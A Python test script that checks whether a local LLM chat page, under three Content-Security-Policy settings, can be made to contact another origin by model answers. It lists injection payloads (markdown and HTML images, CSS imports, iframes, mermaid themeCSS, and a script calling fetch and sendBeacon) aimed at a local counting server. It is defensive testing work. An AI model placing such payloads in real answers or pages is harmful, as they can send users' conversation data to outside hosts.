#!/usr/bin/python3 -I
# What an answer can make the chat page ask of another address by itself (docs/plans/newer-model.md, section 3): the
# engine's own page, pinned b12359, opened in a headless browser under each policy below, and given answers that each
# name an address on another origin in one way. That origin is a server on 127.0.0.1 at a port of its own, which only
# counts what is asked of it. With the suite's stub engine in the model's place (ph3lib.StandIn), so nothing goes on the
# GPU, and beside the household's engine. Development Mac only.
#
#   /usr/bin/python3 -I scripts/photos/outside.py [--webkit] [POLICY ...]
#
# First an ordinary answer (a table, code, math, a diagram), which names no address: what the policy refused of it, and
# whether the math's own font is there. Prints, for each policy and each way, how often the other origin was asked, and
# writes it to runs/outside-<time>/.
import http.server, json, os, sys, threading, time

sys.dont_write_bytecode = True
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ph3lib

BEFORE = "script-src 'self' 'unsafe-inline'; worker-src 'self' blob:; connect-src 'self'"
PICTURES = (BEFORE + "; img-src 'self' data: blob:; media-src 'self' data: blob:; object-src 'none'; base-uri 'none'; "
            "form-action 'self'; frame-ancestors 'none'")
CLOSED = ("default-src 'self'; " + BEFORE + "; style-src 'self' 'unsafe-inline'; font-src 'self' data:; img-src 'self' "
          "data: blob:; media-src 'self' data: blob:; object-src 'none'; base-uri 'none'; form-action 'self'; "
          "frame-ancestors 'none'")
POLICIES = [('before', BEFORE), ('pictures', PICTURES), ('closed', CLOSED)]
ORDINARY = '''| a | b |
|---|---|
| 1 | 2 |

```js
const a = 1;
```

So $$\\int_0^1 x^2\\,dx = \\frac{1}{3}$$

```mermaid
flowchart TD
  A[One] --> B[Two]
```

After-plain.'''
# U is the other origin. Each way is asked in an answer of its own, so that one cannot hide another.
WAYS = [('markdown picture', '![a cat](U/N.png?words=secret)'),
        ('markdown picture by reference', '![a cat][c]\n\n[c]: U/N.png'),
        ('html img', '<img src="U/N.png">'),
        ('html img srcset', '<img srcset="U/N.png 1x"><picture><source srcset="U/N-2.png"><img src="U/N-3.png"></picture>'),
        ('html inline style', '<div style="background:url(U/N.png);height:40px">x</div>'),
        ('html style element', '<style>@import url("U/N.css"); body{background:url(U/N.png)}</style>'),
        ('html stylesheet link', '<link rel="stylesheet" href="U/N.css"><link rel="prefetch" href="U/N.js">'),
        ('html frame', '<iframe src="U/N.html"></iframe>'),
        ('html video and audio', '<video src="U/N.mp4" poster="U/N.png" autoplay></video><audio src="U/N.mp3" autoplay></audio>'),
        ('html object and embed', '<object data="U/N.svg"></object><embed src="U/N.svg">'),
        ('svg image', '<svg width="40" height="40"><image href="U/N.png" width="40" height="40"/></svg>'),
        ('math', '$$\\includegraphics{U/N.png}$$ and $\\href{U/N}{x}$'),
        ('diagram, picture shape', '```mermaid\nflowchart TD\n  A@{ img: "U/N.png", label: "cat", w: 60, h: 60 }\n  A --> B\n```'),
        ('diagram, label', '```mermaid\nflowchart TD\n  A["<img src=\'U/N.png\' />"] --> B\n```'),
        ('diagram, its own styles', '```mermaid\n%%{init: {"themeCSS": "@import url(U/N.css); .node{background:url(U/N.png)}"}}%%\nflowchart TD\n  A --> B\n```'),
        ('html code block', '```html\n<img src="U/N.png"><link rel="stylesheet" href="U/N.css"><iframe src="U/N.html"></iframe>\n```'),
        ('html code block that runs', '```html\n<p>x</p><script>new Image().src = "U/N.png"; fetch("U/N-f").catch(() => 0);'
         ' navigator.sendBeacon("U/N-b", "x"); try { window.open("U/N-o.html") } catch (e) {} location.href = "U/N-l.html";'
         '</script>\n```'),
        ('html code block that moves on', '```html\n<meta http-equiv="refresh" content="0;url=U/N.html"><p>x</p>\n```')]
# The html code blocks once more with the page's own Preview pressed: a person's act, which is still not to leave the Mac.
PREVIEW = "$$('button').filter(b => /preview/i.test(txt(b) + ' ' + (b.getAttribute('aria-label') || '') + ' ' + b.title)).pop()"


class Elsewhere(http.server.BaseHTTPRequestHandler):
    seen = []

    def do_GET(self):
        Elsewhere.seen.append(self.path)
        self.send_response(404)
        self.end_headers()

    do_HEAD = do_POST = do_OPTIONS = do_GET

    def log_message(self, *a):
        pass


def one(run, stub, proxy, name, webkit, other):
    b = ph3lib.WebKit(run, name) if webkit else ph3lib.Browser(run, name)
    out = {'policy': name, 'browser': b.version, 'ways': {}}
    try:
        t = b.tab()
        url = 'http://127.0.0.1:%d/' % proxy.port
        stub.say(ORDINARY)
        t.go(url)
        ph3lib.wait(lambda: t.js("return $$('button').some(b => txt(b) === 'Send')"), 30, 'the page')
        t.js('await say("Question"); return 1')
        t.js('return !!(await until(() => document.body.innerText.includes("After-plain"), 15000))')
        time.sleep(2)
        out['ordinary'] = t.js("return {refused: window.__phV, table: $$('table').length, code: $$('pre code').length,"
                               " math: $$('.katex').length, mathFonts: [...document.fonts].filter(f => /KaTeX/.test(f.family)"
                               " && f.status === 'loaded').length, diagram: $$('svg[id*=mermaid],.mermaid svg').length}")
        for n, (way, words) in enumerate(WAYS):
            mark = 'w%02d' % n
            stub.say('Before.\n\n' + words.replace('U/', other + '/').replace('N', mark) + '\n\nAfter-%s.' % mark)
            t.go(url)
            ph3lib.wait(lambda: t.js("return $$('button').some(b => txt(b) === 'Send')"), 30, 'the page')
            t.js('await say(%s); return 1' % json.dumps('Question ' + mark))
            shown = bool(t.js('return !!(await until(() => document.body.innerText.includes("After-%s"), 15000))' % mark))
            time.sleep(1.5)
            r = {'shown': shown, 'asked': [p for p in Elsewhere.seen if '/' + mark in p]}
            if way.startswith('html code block') and t.js('return !!%s' % PREVIEW):
                n0 = len(Elsewhere.seen)
                t.js('%s.click(); return 1' % PREVIEW)
                time.sleep(2)
                r['preview'] = Elsewhere.seen[n0:]
                r['preview_open'] = t.js("return $$('iframe').length")
            out['ways'][way] = r
    finally:
        b.close()
    return out


def main():
    webkit = '--webkit' in sys.argv[1:]
    names = [a for a in sys.argv[1:] if a != '--webkit']
    run = os.path.join(ph3lib.WS, 'runs', ('outside-webkit-' if webkit else 'outside-') + time.strftime('%Y%m%d-%H%M%S'))
    os.makedirs(run)
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Elsewhere)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    other = 'http://127.0.0.1:%d' % srv.server_address[1]
    stub = proxy = None
    results = []
    try:
        stub = ph3lib.StandIn(run)
        proxy = ph3lib.Proxy(os.path.join(run, 'proxy'), stub.port, key=stub.key)
        for name, pol in POLICIES:
            if names and name not in names:
                continue
            Elsewhere.seen.clear()
            proxy.set_policy(pol)
            r = one(run, stub, proxy, name, webkit, other)
            r['policy_text'] = pol
            results.append(r)
            print('== %s, %s' % (name, r['browser']))
            print('  ordinary answer: %s' % json.dumps(r['ordinary']))
            for way, w in r['ways'].items():
                print('  %-32s %s%s%s' % (way, 'asked %d: %s' % (len(w['asked']), ' '.join(sorted(set(w['asked'])))) if w['asked']
                                          else 'nothing asked', '' if w['shown'] else '  (THE ANSWER WAS NOT SHOWN)',
                                          '; preview pressed, asked %s, frames %s' % (w['preview'] or 'nothing', w['preview_open'])
                                          if 'preview' in w else ''), flush=True)
    finally:
        if proxy:
            proxy.stop()
        if stub:
            stub.stop()
        srv.shutdown()
        json.dump(results, open(os.path.join(run, 'results.json'), 'w'), indent=1)
    print('run folder:', run)


main()
